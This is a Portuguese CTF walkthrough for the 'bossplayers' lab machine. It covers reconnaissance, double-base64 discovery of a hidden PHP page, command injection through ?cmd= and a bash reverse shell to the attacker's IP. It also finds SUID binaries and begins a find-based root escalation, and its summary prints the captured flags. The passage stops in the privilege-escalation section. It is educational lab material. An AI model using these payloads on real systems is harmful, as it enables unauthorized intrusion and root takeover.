---
tags:
  - offsec
  - ctf
  - command-injection
  - suid
  - linux
  - web
  - base64
  - apache
alvo: 192.168.200.20
servico: HTTP (Apache 2.4.38), SSH (OpenSSH 7.9p1)
cve: N/A — vulnerabilidade de design (falta de sanitização + SUID mal configurado)
nivel: Fácil
status: Concluído ✅
data: 2026-07-21
---

# Walkthrough — Bossplayers CTF (192.168.200.20)
## Command Injection + SUID /usr/bin/find

> **Máquina:** bossplayers | **SO:** Linux Debian | **Dificuldade:** ★☆☆☆☆
> **Flags:** `local.txt` (user) + `proof.txt` (root)
> **Tema central:** descoberta de endpoint oculto via segredo em HTML, injeção de comando sem sanitização e escalada de privilégios através de SUID no binário `find`.

---

## Índice

1. [Como Pensar — Cadeia de Exploração](#1-como-pensar--cadeia-de-exploração)
2. [Pré-requisitos](#2-pré-requisitos)
3. [Fase 1 — Reconhecimento (Nmap)](#3-fase-1--reconhecimento-nmap)
4. [Fase 2 — Enumeração Web](#4-fase-2--enumeração-web)
5. [Fase 3 — Exploração: Command Injection](#5-fase-3--exploração-command-injection)
6. [Fase 4 — Pós-exploração como www-data](#6-fase-4--pós-exploração-como-www-data)
7. [Fase 5 — Escalada de Privilégios: SUID find](#7-fase-5--escalada-de-privilégios-suid-find)
8. [Fase 6 — Captura das Flags](#8-fase-6--captura-das-flags)
9. [Causa Raiz e Correção](#9-causa-raiz-e-correção)
10. [Checklist do Pentester](#10-checklist-do-pentester)
11. [Glossário](#11-glossário)
12. [Auditoria do Writeup](#12-auditoria-do-writeup)

---

## 1. Como Pensar — Cadeia de Exploração

Antes de executar qualquer comando, o pentester precisa ter um mapa mental do que está acontecendo. Abaixo está a cadeia completa desta máquina, **do início ao root**, para você fixar a lógica antes de entrar nos detalhes:

```
[Atacante 192.168.45.240] ──VPN──► [Alvo 192.168.200.20]

RECONHECIMENTO
└── nmap: porta 22 (SSH) e porta 80 (HTTP Apache)

ENUMERAÇÃO WEB
└── Página inicial → código-fonte tem comentário HTML
    └── base64 → base64 → "workinginprogress.php"
        └── Página revela TODO: "Test ping command" (pista de command injection)

EXPLORAÇÃO
└── Testar parâmetros ?cmd=, ?ping=, ?ip= na URL
    └── ?cmd=id → retorna uid=33(www-data) → COMMAND INJECTION CONFIRMADA
        └── Qualquer comando Unix é executado pelo servidor como www-data

PÓS-EXPLORAÇÃO (www-data)
└── sudo -l → sudo não encontrado
└── find / -perm -4000 → /usr/bin/find tem SUID!

ESCALADA DE PRIVILÉGIOS
└── /usr/bin/find -exec bash -p → executa bash com euid=0 (root)
    └── euid=0 = permissão de leitura de qualquer arquivo no sistema

CAPTURA DAS FLAGS
└── /home/local.txt (user flag)  → acf07d641e014a4cf7cf751dbe0f9adc
└── /root/proof.txt (root flag)  → 4c7b6b57c382c5a1ba3ab4ba38f4551c
```

**Por que essa ordem importa?**
Em pentest, nunca pulamos etapas. Cada fase alimenta a próxima com informação: sem o nmap não sabemos que há HTTP, sem ler o fonte do HTML não achamos o endpoint oculto, sem o endpoint não há command injection, sem command injection não escalamos privilégios. A metodologia protege contra rabbit holes (tempo perdido em caminhos errados).

---

## 2. Pré-requisitos

| Item | Valor nesta sessão | Observação |
|---|---|---|
| IP do alvo | `192.168.200.20` | Fixo neste lab |
| IP do atacante (tun0) | `192.168.45.240` | **Varia por usuário** — descubra com `ip addr show tun0` |
| Interface de rede | `tun0` | Interface da VPN OffSec/HTB |
| OS do atacante | Kali Linux (GUI) | Terminal + Firefox disponíveis |
| Ferramentas necessárias | `nmap`, `curl`, `whatweb`, `nc` | Todas pré-instaladas no Kali |
| Porta do listener | `4455` | Para receber a reverse shell |

> ⚠️ **Substitua `192.168.45.240` pelo seu IP real de tun0 em todos os comandos desta sessão.** Para descobrir: abra um terminal e execute `ip addr show tun0 | grep "inet "`. O número após `inet` é o seu IP.

---

## 3. Fase 1 — Reconhecimento (Nmap)

### Conceito: por que começamos com nmap?

Antes de atacar qualquer sistema, precisamos saber **quais portas estão abertas** e **quais serviços estão rodando nelas**. Uma porta aberta é uma "porta de entrada" potencial para o ataque. Sem saber quais existem, estaríamos tentando arrombar todas as portas de um prédio de forma aleatória.

O `nmap` (Network Mapper) é a ferramenta padrão para essa descoberta. Fazemos **dois scans em sequência**:
- **Etapa 1:** scan rápido de TODAS as 65.535 portas para descobrir quais estão abertas
- **Etapa 2:** scan detalhado apenas nas portas encontradas, para identificar serviço e versão

Esse fluxo é mais eficiente do que fazer um único scan detalhado em todas as portas (o que demoraria muito mais).

---

### Etapa 1a — Descoberta rápida de portas

**Objetivo:** varrer todas as 65.535 portas TCP o mais rápido possível para saber quais estão abertas. Não nos importamos com detalhes ainda — só queremos a lista de portas.

🖥️ **Na interface (jeito simples):**
Abra um terminal no Kali (atalho: `Ctrl+Alt+T` ou clique no ícone de terminal na barra de tarefas) e cole o comando abaixo:

```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.200.20
```

🤖 **Como eu fiz (headless — mesmo comando):**
```bash
nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.200.20
```

**Saída obtida:**
```
Starting Nmap 7.99 ( https://nmap.org ) at 2026-07-21 20:11 -0400
Nmap scan report for 192.168.200.20
Host is up (0.15s latency).
Not shown: 65525 closed tcp ports (reset), 8 filtered tcp ports (no-response)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 14.93 seconds
```

**Tabela de parâmetros:**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p-` | Escaneia todas as portas de 1 a 65.535 | Sem isso o nmap só escaneia as ~1.000 portas mais comuns e pode perder serviços em portas incomuns |
| `--open` | Mostra apenas portas no estado "open" (aberto) | Filtra o ruído de portas fechadas e filtradas — só interessa o que está acessível |
| `-T5` | Velocidade máxima ("insane") | Labs de CTF toleram agressividade; economiza tempo. Em redes reais, prefira `-T3` para não ser detectado |
| `--min-rate=5000` | Garante envio mínimo de 5.000 pacotes por segundo | Impede que o nmap desacelere automaticamente — scan termina em ~15 segundos em vez de minutos |
| `-Pn` | Desativa o ping de descoberta ICMP | Muitos hosts de lab bloqueiam ICMP; sem isso o nmap pensaria que o host está "off" e pularia o scan |
| `-n` | Desativa resolução DNS | O nmap não perde tempo tentando resolver IPs em nomes — mais rápido e sem dependência de DNS |
| `192.168.200.20` | IP do alvo | Valor real do nosso alvo nesta sessão |

**O que observar na saída:**
- `22/tcp open ssh` → há um servidor SSH. Porta importante para pivôs futuros (conexão com credenciais encontradas).
- `80/tcp open http` → há um servidor web. Essa é nossa superfície de ataque principal.
- Apenas 2 portas abertas → superfície pequena; o caminho provavelmente passa pelo HTTP.

---

### Etapa 1b — Scan detalhado nas portas encontradas

**Objetivo:** agora que sabemos as portas (22 e 80), queremos saber **qual software exato** está rodando e **qual versão**, pois versão → CVE potencial.

🖥️ **Na interface:**
No mesmo terminal, execute:

```bash
nmap -p22,80 -sC -sV -oN /tmp/nmap_192.168.200.20.txt 192.168.200.20
```

> ⚠️ Note que usamos `22,80` — os valores reais encontrados na etapa anterior. Não use variável nem copie de cabeça; confirme as portas na saída do scan anterior.

**Saída obtida:**
```
Starting Nmap 7.99 ( https://nmap.org )
Nmap scan report for 192.168.200.20
Host is up (0.19s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10 (protocol 2.0)
| ssh-hostkey:
|   2048 ac:0d:1e:71:40:ef:6e:65:91:95:8d:1c:13:13:8e:3e (RSA)
|   256 24:9e:27:18:df:a4:78:3b:0d:11:8a:92:72:bd:05:8d (ECDSA)
|_  256 26:32:8d:73:89:05:29:43:8e:a1:13:ba:4f:83:53:f8 (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-title: Site doesn't have a title (text/html).
|_http-server-header: Apache/2.4.38 (Debian)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

**Tabela de parâmetros:**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-p22,80` | Escaneia apenas as portas 22 e 80 | Concentrar o scan detalhado nas portas que sabemos que existem — mais rápido e focado |
| `-sC` | Roda scripts NSE (Nmap Scripting Engine) padrão | Scripts automáticos que extraem info extra: título da página, certificados SSL, versão de SMB, etc. |
| `-sV` | Detecta a versão do serviço em cada porta | A versão exata é o que leva ao CVE correto — "Apache 2.4.38" é mais útil que só "http" |
| `-oN /tmp/nmap_192.168.200.20.txt` | Salva a saída em arquivo no formato "normal" (legível) | Permite consultar depois sem refazer o scan; `/tmp/` é o diretório de trabalho temporário |
| `192.168.200.20` | IP do alvo | — |

**O que observar na saída:**
- **`OpenSSH 7.9p1 Debian 10`** → versão do SSH. Não há CVEs críticos conhecidos nessa versão. SSH aqui provavelmente só serve se acharmos credenciais.
- **`Apache httpd 2.4.38 (Debian)`** → servidor web Apache versão 2.4.38. Versão relativamente antiga (2019), mas sem CVE diretamente explorado nesta máquina.
- **`http-title: Site doesn't have a title`** → a página principal não tem título definido. Pode ser uma página simples ou em construção.
- **`Service Info: OS: Linux`** → confirmado: sistema Linux. Comandos de shell serão Unix/bash.

**Decisão após o nmap:**
Nenhum CVE imediato para as versões encontradas. O vetor de ataque está na **aplicação web** rodando no Apache — vamos enumerá-la a fundo.

---

## 4. Fase 2 — Enumeração Web

### Conceito: por que enumerar a web?

Um servidor web pode ter dezenas de arquivos e diretórios que não estão linkados na página principal. A enumeração web é o processo de "mapear" tudo que o servidor expõe: cabeçalhos de resposta (revelam tecnologias), código-fonte da página (pode conter pistas ocultas), arquivos sensíveis padrão (robots.txt, .env, etc.) e páginas escondidas.

O objetivo é entender **o que está rodando** e **onde estão os pontos de entrada** antes de tentar qualquer ataque.

---

### Etapa 2a — Cabeçalhos HTTP

**Objetivo:** o servidor "se apresenta" nos cabeçalhos de resposta HTTP. Com um simples `curl -sI` podemos ver qual software e versão está sendo usado — sem nem carregar a página.

🖥️ **Na interface:**
Abra o Firefox e acesse `http://192.168.200.20`. Pressione `F12` para abrir as Ferramentas de Desenvolvedor → aba **Network** → clique em qualquer requisição → aba **Headers**. Procure por `Server`, `X-Powered-By`, `Location`.

🤖 **Como eu fiz (headless):**

```bash
curl -sI http://192.168.200.20 | grep -iE "server|x-powered|location|set-cookie"
```

**Explicação dos operadores:**
- `curl -sI`: o `-I` faz uma requisição HEAD (só cabeçalhos, sem corpo da página); o `-s` é "silent" (silencioso — não mostra barra de progresso)
- `|` (pipe): pega a saída do `curl` e passa como entrada para o `grep`
- `grep -iE "server|x-powered|location|set-cookie"`: filtra as linhas que contêm qualquer um desses termos; `-i` ignora maiúsculas/minúsculas; `-E` ativa expressões regulares (o `|` dentro das aspas significa "ou")

**Saída obtida:**
```
Server: Apache/2.4.38 (Debian)
```

**Tabela de parâmetros (curl):**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | Silent: sem barra de progresso | Saída limpa, sem ruído de porcentagem |
| `-I` | HEAD request: baixa só cabeçalhos, não o corpo | Rápido; queremos só os metadados do servidor |

**O que observar:**
- Apenas `Server: Apache/2.4.38` aparece. Nenhum `X-Powered-By` (não expõe versão de PHP), nenhum `Location` (sem redirecionamento para domínio virtual). Isso significa que não precisamos adicionar nada ao `/etc/hosts`.

---

### Etapa 2b — Fingerprint com WhatWeb

**Objetivo:** o `curl -sI` é rápido mas limitado. O `whatweb` tem uma base de assinaturas com centenas de CMSs, frameworks e tecnologias — ele faz muito mais testes de reconhecimento com um único comando, economizando tempo.

🖥️ **Na interface:**
No terminal:

```bash
whatweb http://192.168.200.20
```

🤖 **Como eu fiz (mesmo comando):**
```bash
whatweb http://192.168.200.20
```

**Saída obtida:**
```
http://192.168.200.20 [200 OK] Apache[2.4.38], Country[RESERVED][ZZ], HTML5, HTTPServer[Debian Linux][Apache/2.4.38 (Debian)], IP[192.168.200.20]
```

**O que observar:**
- `HTML5` → página usa HTML5 simples, sem CMS identificado (sem WordPress, Joomla, Drupal, etc.)
- Nenhuma versão de PHP detectada, nenhum framework JavaScript reconhecido
- **Conclusão:** não há CMS com CVE pronto para usar. Precisamos explorar a aplicação manualmente.

---

### Etapa 2c — Lendo o código-fonte da página principal

**Objetivo:** o código-fonte HTML de uma página frequentemente contém pistas que o navegador não exibe visualmente — comentários de desenvolvimento, paths ocultos, credenciais esquecidas, tokens. **Sempre leia o fonte antes de usar ferramentas de force brute.**

🖥️ **Na interface (Firefox):**
Com a página `http://192.168.200.20` aberta no Firefox, pressione `Ctrl+U` para abrir o código-fonte em uma nova aba. Leia linha por linha.

🤖 **Como eu fiz (headless):**
```bash
curl -s http://192.168.200.20/
```

**Saída obtida (conteúdo completo da página):**
```html
<!DOCTYPE html>
<html>
<body>

<h2>bossplayers CTF - created by Cuong Nguyen</h2>
<p>Difficulty Level: [* ] [ ] [ ] [ ] [ ]</p>
<p>Description: Hello! Extremely easy CTF that I created for those who want to get their feet wet.
Have a methodology and avoid the rabbit holes! I hope you enjoy this and most importantly,
please have fun!</p>
<p>Website: sudocuong.com</p>

</body>
</html>

<!--WkRJNWVXRXliSFZhTW14MVkwaEtkbG96U214ak0wMTFZMGRvZDBOblBUMEsK-->
```

**O que observar:**
- **`<!-- ... -->`** — comentário HTML. O navegador não exibe o conteúdo de comentários na tela, mas eles são visíveis no código-fonte. Desenvolvedores frequentemente deixam comentários com informações sensíveis por esquecimento.
- A string dentro do comentário parece texto aleatório: `WkRJNWVXRXliSFZhTW14MVkwaEtkbG96U214ak0wMTFZMGRvZDBOblBUMEsK` — isso tem a aparência característica de codificação **base64** (letras maiúsculas, minúsculas, números, sem caracteres especiais, comprimento múltiplo de 4).

**Hipótese:** essa string é base64 que esconde algum caminho ou informação relevante. Vamos decodificá-la.

---

### Etapa 2d — Verificação de arquivos sensíveis padrão

**Objetivo:** antes de qualquer força bruta de diretórios, sempre checamos os arquivos que mais frequentemente revelam informações — custo baixo, retorno potencialmente alto.

🖥️ **Na interface:**
Abra cada um dos seguintes endereços no Firefox e observe o código de resposta:
- `http://192.168.200.20/robots.txt`
- `http://192.168.200.20/.env`
- `http://192.168.200.20/.git/HEAD`

🤖 **Como eu fiz (headless — loop bash):**
```bash
for f in robots.txt .env .git/HEAD phpinfo.php admin.php wp-config.php config.php backup.zip; do
  CODE=$(curl -so /dev/null -w "%{http_code}" http://192.168.200.20/$f)
  [ "$CODE" != "404" ] && echo "$CODE → $f"
done
```

**Explicação do loop:**
- `for f in robots.txt .env ...`: loop que a cada iteração coloca um nome de arquivo na variável `$f`
- `CODE=$(curl ...)`: o `$(...)` executa o curl e guarda a saída na variável `CODE`
- `curl -so /dev/null -w "%{http_code}"`: `-s` silencioso; `-o /dev/null` descarta o corpo da resposta (só queremos o código); `-w "%{http_code}"` faz o curl imprimir só o código HTTP (200, 404, etc.)
- `[ "$CODE" != "404" ] && echo "..."`: verifica se o código é diferente de 404; se sim, exibe a linha; `&&` só executa o `echo` se a condição à esquerda for verdadeira

**Saída obtida:**
```
200 → robots.txt
```

**O que observar:** apenas `robots.txt` retornou `200 OK` (existe no servidor). Vamos ler o conteúdo dele.

---

### Etapa 2e — Lendo robots.txt

**Objetivo:** o `robots.txt` instrui bots de busca sobre quais páginas não indexar. Administradores às vezes listam diretórios sensíveis ali para "escondê-los" dos buscadores — o que paradoxalmente os torna mais fáceis de encontrar durante um pentest.

🖥️ **Na interface:**
Acesse `http://192.168.200.20/robots.txt` diretamente no Firefox.

🤖 **Como eu fiz:**
```bash
curl -s http://192.168.200.20/robots.txt
```

**Saída obtida:**
```
super secret password - bG9sIHRyeSBoYXJkZXIgYnJvCg==
```

**Análise:** outra string base64. O texto "super secret password" sugere que é uma senha — mas a mensagem "try harder bro" (trabalhe mais) após decodificar é um troll comum em CTFs. Vamos verificar de qualquer forma.

---

### Etapa 2f — Decodificando as cadeias base64

**Conceito: o que é base64?**

Base64 é uma forma de **codificação** (não criptografia!) que transforma dados binários em texto usando apenas 64 caracteres seguros para transmissão (A-Z, a-z, 0-9, `+`, `/`). É reversível por qualquer pessoa sem nenhuma chave — basta usar `base64 -d` para decodificar. Programadores usam base64 para embeder dados em JSON, HTML e URLs. Em CTFs é frequentemente usada para "esconder" strings de uma leitura casual.

**Como reconhecer base64:**
- Comprimento é múltiplo de 4 (pode ter `=` de padding no final)
- Usa apenas A-Z, a-z, 0-9, `+`, `/`, `=`
- Decodificar no terminal: `echo "STRING" | base64 -d`

**Decodificando o comentário do HTML (primeiro base64):**

🖥️ **Na interface / no terminal:**
```bash
echo "WkRJNWVXRXliSFZhTW14MVkwaEtkbG96U214ak0wMTFZMGRvZDBOblBUMEsK" | base64 -d
```

**Explicação dos operadores:**
- `echo "STRING"`: imprime a string no terminal
- `|`: passa a saída do `echo` para o `base64 -d`
- `base64 -d`: decodifica a entrada base64 para texto original; `-d` significa "decode" (decodificar)

**Saída obtida:**
```
ZDI5eWEybHVaMmx1Y0hKdlozSmxjM011Y0dod0NnPT0K
```

**Observação:** o resultado é *outra* string base64! Isso é uma cadeia dupla — precisamos decodificar novamente.

**Decodificando o segundo nível (double base64):**

🖥️ **Na interface / no terminal:**
```bash
echo "WkRJNWVXRXliSFZhTW14MVkwaEtkbG96U214ak0wMTFZMGRvZDBOblBUMEsK" | base64 -d | base64 -d
```

**Explicação do operador adicional:**
- O segundo `| base64 -d` recebe a saída do primeiro `base64 -d` e decodifica novamente
- É uma cadeia de pipes: `echo` → `base64 -d` → `base64 -d`

**Saída obtida:**
```
workinginprogress.php
```

**Nome de arquivo PHP!** Esta é a pista principal da máquina — um endpoint escondido em dupla codificação base64 no comentário HTML.

**Decodificando a "senha" do robots.txt:**
```bash
echo "bG9sIHRyeSBoYXJkZXIgYnJvCg==" | base64 -d
```

**Saída obtida:**
```
lol try harder bro
```

Confirmado: era um troll. O único dado real era o comentário no HTML.

---

### Etapa 2g — Acessando o endpoint oculto

**Objetivo:** investigar o arquivo `workinginprogress.php` descoberto via base64. Em CTFs, qualquer endpoint descoberto por técnicas não-óbvias quase sempre é relevante para o ataque.

🖥️ **Na interface:**
Acesse no Firefox: `http://192.168.200.20/workinginprogress.php`

🤖 **Como eu fiz:**
```bash
curl -s http://192.168.200.20/workinginprogress.php
```

**Saída obtida (HTML renderizado):**
```html
<html>
<body>

<h3>System Install:</h3>
<p>Linux Debian - [*]</p>
<p>APACHE2 - [*]</p>
<p>PHP - [*]</p>

<h3>Outstanding:</h3>
<p>Test ping command - [ ]</p>
<p>Fix Privilege Escalation - [ ]</p>

<h3>Completed:</h3>
<p>Say Hi to Haley - [*]</p>

</body>
</html>
```

**O que observar — análise crítica da página:**

Esta página parece uma lista de tarefas de desenvolvimento. Dois itens estão **pendentes** (`[ ]`):

1. **`Test ping command`** — "Testar comando ping". O servidor ainda não implementou ou testou uma funcionalidade de ping. Isso é uma **pista fortíssima**: se há uma funcionalidade de ping, provavelmente ela recebe um endereço IP como entrada e executa `ping` no sistema operacional. Funções que executam comandos do sistema baseados em entrada do usuário são **candidatas clássicas a command injection**.

2. **`Fix Privilege Escalation`** — "Corrigir Escalada de Privilégios". O próprio desenvolvedor sabe que há uma vulnerabilidade de privesc! Isso confirma nosso caminho de ataque.

**Hipótese formada:** existe um parâmetro URL (como `?cmd=`, `?ping=`, `?ip=`) que passa a entrada do usuário para um comando do sistema sem sanitização. Vamos testar.

---

## 5. Fase 3 — Exploração: Command Injection

### Conceito: o que é Command Injection?

**Command Injection** (Injeção de Comando) é uma vulnerabilidade onde a aplicação web passa **entrada controlada pelo usuário** diretamente para o sistema operacional sem sanitizar (limpar) os dados.

**Exemplo de código PHP vulnerável:**
```php
<?php
$ip = $_GET['ip'];            // Pega o valor do parâmetro ?ip= da URL
echo shell_exec("ping -c 1 $ip");  // Executa: ping -c 1 [o que o usuário digitou]
?>
```

Se o usuário digitar `127.0.0.1`, o sistema executa: `ping -c 1 127.0.0.1` ✅
Se o usuário digitar `127.0.0.1; id`, o sistema executa: `ping -c 1 127.0.0.1; id` ← **Executa dois comandos!**

O operador `;` no shell Unix significa "execute o próximo comando em sequência". Outros operadores de injeção comuns: `&&`, `||`, `|` (pipe), `$(comando)`.

**Por que isso é tão grave?** O servidor web roda como um usuário do sistema (geralmente `www-data` ou similar). Tudo que o servidor pode fazer, o atacante pode fazer — ler arquivos, criar conexões de rede, escrever arquivos.

---

### Etapa 3a — Descoberta do parâmetro vulnerável

**Hipótese:** a funcionalidade de "ping command" usa um parâmetro GET na URL para receber o endereço IP. Os nomes mais comuns para esse tipo de parâmetro são: `cmd`, `command`, `ping`, `ip`, `host`, `exec`.

**Estratégia:** testar cada um com um comando simples (`id`) e observar se o servidor executa e retorna a saída.

**Payload de teste:** em vez de um IP real, vamos enviar `id` — um comando Unix que mostra o usuário atual. Se a saída do `id` aparecer na resposta HTTP, confirmamos command injection.

🖥️ **Na interface (Firefox):**
Digite diretamente na barra de endereços:
- `http://192.168.200.20/workinginprogress.php?cmd=id`
- `http://192.168.200.20/workinginprogress.php?ping=127.0.0.1`
- `http://192.168.200.20/workinginprogress.php?ip=127.0.0.1`

Pressione Enter em cada um e observe a resposta no navegador.

🤖 **Como eu fiz (headless — os três de uma vez):**

**Payload executado no alvo — não executar isoladamente no atacante.**
Os comandos abaixo são enviados via HTTP para o servidor em `192.168.200.20`. O servidor interpreta o parâmetro e executa no SO do alvo. O atacante só vê a saída na resposta HTTP — não está executando `id` localmente.

```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=id"
```

**Saída obtida (trecho relevante após o HTML da página):**
```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

**Command injection confirmada no parâmetro `?cmd=`!**

**Fluxo completo do que aconteceu:**
```
Atacante digita na URL:  ?cmd=id
                              ↓
PHP no servidor recebe:  $_GET['cmd'] = "id"
                              ↓
PHP executa no SO:       shell_exec("id")   ← ou similar
                              ↓
SO executa:              id
                              ↓
Resultado retorna:       uid=33(www-data) gid=33(www-data) groups=33(www-data)
                              ↓
PHP embebe na página HTML e envia de volta ao navegador
```

**Tabela de parâmetros (curl):**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-s` | Silent: sem barra de progresso | Saída limpa |
| `"http://...?cmd=id"` | URL com parâmetro de teste | As aspas duplas envolvem a URL inteira para o shell não interpretar `?` e `=` como caracteres especiais |

---

### Etapa 3b — Reverse Shell via Command Injection

**Conceito: o que é uma reverse shell?**

Uma reverse shell é uma conexão de terminal que sai do alvo e se conecta ao atacante (ao contrário do SSH, onde o atacante se conecta ao alvo). Usamos isso porque o alvo geralmente não tem firewall de saída configurado — ele pode se conectar para fora livremente.

O fluxo:
```
Atacante: nc -lnvp 4455    ← fica "ouvindo" (listening) na porta 4455
Alvo:     bash -i >& /dev/tcp/192.168.45.240/4455 0>&1   ← se conecta ao atacante
```

Após a conexão, o atacante tem um terminal interativo no alvo.

**Passo 1: Iniciar o listener (ouvinte) na máquina do atacante**

🖥️ **Na interface:**
Abra um **segundo terminal** no Kali (não feche o primeiro) e execute:

```bash
nc -lnvp 4455
```

**Tabela de parâmetros (nc):**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `-l` | Listen mode: aguarda conexões entrantes | Sem isso o nc tenta se conectar a outro host (modo cliente) |
| `-n` | Sem resolução DNS | Mais rápido; evita erros se DNS não estiver configurado |
| `-v` | Verbose: mostra mensagens de conexão | Permite ver quando o alvo se conecta |
| `-p 4455` | Porta 4455 para ouvir | Porta arbitrária acima de 1024 (portas abaixo precisam de root) |

O terminal ficará parado com `listening on [any] 4455 ...` — isso é normal. Ele aguarda o alvo se conectar.

**Passo 2: Enviar o payload de reverse shell via command injection**

🖥️ **Na interface (Firefox):**
No primeiro terminal (ou no Firefox), envie o payload. O URL deve ser:

```
http://192.168.200.20/workinginprogress.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.45.240/4455+0>%261'
```

> ⚠️ Substitua `192.168.45.240` pelo seu IP real de tun0.

Note: os `+` substituem espaços na URL. `%26` é `&` codificado em URL. `%261` é `&1` codificado.

🤖 **Como eu fiz (headless):**
```bash
curl -s "http://192.168.200.20/workinginprogress.php?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/192.168.45.240/4455+0>%261'"
```

**Payload real enviado ao alvo:**

O parâmetro `cmd` vai receber: `bash -c 'bash -i >& /dev/tcp/192.168.45.240/4455 0>&1'`

| Parte do payload | O que faz |
|---|---|
| `bash -c '...'` | Executa o conteúdo entre aspas como um comando bash |
| `bash -i` | Abre um bash interativo (`-i` = interactive) |
| `>&` | Redireciona stdout (saída padrão) **e** stderr (erros) |
| `/dev/tcp/192.168.45.240/4455` | Pseudo-dispositivo Linux: abre conexão TCP para o IP:porta especificados |
| `0>&1` | Redireciona stdin (entrada do teclado) para o mesmo lugar que stdout; `0` é stdin, `>` redireciona, `&1` referencia o file descriptor 1 (stdout). Isso garante que o que o atacante digitar seja enviado para o alvo |

**Saída no terminal do listener (após o alvo se conectar):**
```
listening on [any] 4455 ...
connect to [192.168.45.240] from (UNKNOWN) [192.168.200.20] 33976
bash: cannot set terminal process group (642): Inappropriate ioctl for device
bash: no job control in this shell
www-data@bossplayers:/var/www/html$
```

Temos uma shell como `www-data` no servidor `bossplayers`. A mensagem de erro sobre "terminal process group" é esperada em shells não-interativas — não é um problema.

---

## 6. Fase 4 — Pós-exploração como www-data

**Conceito: por que não paramos aqui?**

Temos acesso ao servidor, mas como `www-data` — o usuário do servidor web. Esse usuário tem permissões muito limitadas: pode ler arquivos do site, mas não pode acessar arquivos de outros usuários, muito menos os de `root`. As flags estão em `/home/` (user flag) e `/root/` (root flag), que exigem mais permissões. Precisamos **escalar privilégios**.

Antes de escalar, fazemos um reconhecimento rápido para identificar o caminho mais fácil.

---

### Etapa 4a — Verificar sudo

**Objetivo:** `sudo` permite que um usuário execute comandos como outro usuário (geralmente root). Se `www-data` tiver permissão de sudo para algum comando, é o caminho mais rápido para root.

**Payload executado no alvo — não executar isoladamente no atacante.**

🖥️ **Na interface (terminal com a shell remota):**
No terminal onde está a reverse shell, execute:

```
sudo -l 2>&1
```

**Explicação dos operadores:**
- `sudo -l`: lista os comandos que o usuário atual pode executar via sudo; `-l` = list
- `2>&1`: redireciona stderr (file descriptor 2) para stdout (file descriptor 1); `2>` redireciona stderr; `&1` é "para o mesmo lugar que stdout". Fazemos isso para ver mensagens de erro junto com a saída normal, pois "sudo not found" sairia como erro, não como saída.

**Saída obtida:**
```
sh: 1: sudo: not found
```

Sudo não está instalado nesta máquina. Descartado.

---

### Etapa 4b — Buscar binários SUID

**Objetivo:** identificar binários com a permissão SUID que possam ser abusados para executar comandos como root.

> **O que é SUID?** — explicação completa na próxima fase.

**Payload executado no alvo — não executar isoladamente no atacante.**

🖥️ **Na interface (na shell remota):**
```
find / -perm -4000 -type f 2>/dev/null
```

**Explicação dos operadores:**
- `2>/dev/null`: redireciona stderr (erros — como "Permission denied") para `/dev/null` (lixo do sistema, descarta). Sem isso, teríamos centenas de linhas de erro poluindo a saída. `2>` redireciona o file descriptor 2 (stderr); `/dev/null` é o "buraco negro" do Linux.

**Tabela de parâmetros (find):**

| Parâmetro | O que faz | Por que usamos aqui |
|---|---|---|
| `/` | Diretório inicial do scan | Começar da raiz para não perder nada |
| `-perm -4000` | Arquivos com o bit SUID ativado | O `-4000` é a representação octal do bit SUID; o `-` na frente significa "pelo menos estes bits" (não exato) |
| `-type f` | Apenas arquivos regulares | Exclui diretórios e links simbólicos |
| `2>/dev/null` | Descarta mensagens de erro | Evita poluição de "Permission denied" nos diretórios sem acesso |

**Saída obtida:**
```
/usr/bin/mount
/usr/bin/umount
/usr/bin/gpasswd
/usr/bin/su
/usr/bin/chsh
/usr/bin/grep
/usr/bin/chfn
/usr/bin/passwd
/usr/bin/fusermount
/usr/bin/find
/usr/bin/newgrp
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
/usr/lib/openssh/ssh-keysign
/usr/lib/eject/dmcrypt-get-device
```

**O que observar na saída:**
A maioria dos binários SUID listados (`mount`, `umount`, `passwd`, `su`, `newgrp`) são normais em sistemas Linux — eles precisam de SUID para funcionar corretamente.

O item que salta aos olhos é **`/usr/bin/find`**. O `find` é uma ferramenta genérica de busca de arquivos — ela **não precisa** de privilégios elevados para funcionar na maioria dos casos. Ter SUID no `find` é uma misconfiguration clássica que permite escalada de privilégios.

---

## 7. Fase 5 — Escalada de Privilégios: SUID find

### Conceito: o que é SUID e por que é perigoso?

**SUID (Set User ID upon execution)** é uma permissão especial em arquivos executáveis no Linux. Quando um binário tem o bit SUID ativado, ele é executado com os privilégios do **dono do arquivo** (geralmente root), independentemente de quem o executar.

**Analogia:** imagine uma chave mestra de hotel. Qualquer funcionário que pegar a chave (qualquer usuário do sistema) pode abrir qualquer quarto (executar com permissões de root). O perigo não é a chave existir — é ela estar disponível para quem não deveria usá-la para fins não autorizados.

**Como verificar o bit SUID:**
```bash
ls -la /usr/bin/find
```
Saída esperada: `-rwsr-xr-x` — o `s` no lugar do `x` na posição do dono indica SUID.

**Por que `find` com SUID é explorável?**
O `find` tem a opção `-exec` que permite executar **qualquer comando** para cada arquivo encontrado. Se o `find` roda como root (via SUID), o comando em `-exec` também roda como root.

---

### Etapa 5a — Confirmar o SUID e a escalada

**Referência:** `https://gtfobins.github.io/gtfobins/find/#suid`

GTFOBins é um projeto público que documenta como binários Unix legítimos podem ser abusados para escalar privilégios, sair de jails, etc. Para cada binário, há técnicas específicas. Para `find` com SUID:

```bash
find . -exec /bin/bash -p \; -quit
```

Mas como estamos usando a **injeção de comando via HTTP** (não temos uma shell interativa estável), precisamos adaptar a técnica para executar um comando específico e capturar a saída. Usaremos o `find` para copiar arquivos protegidos para o webroot onde podemos lê-los via HTTP.

---

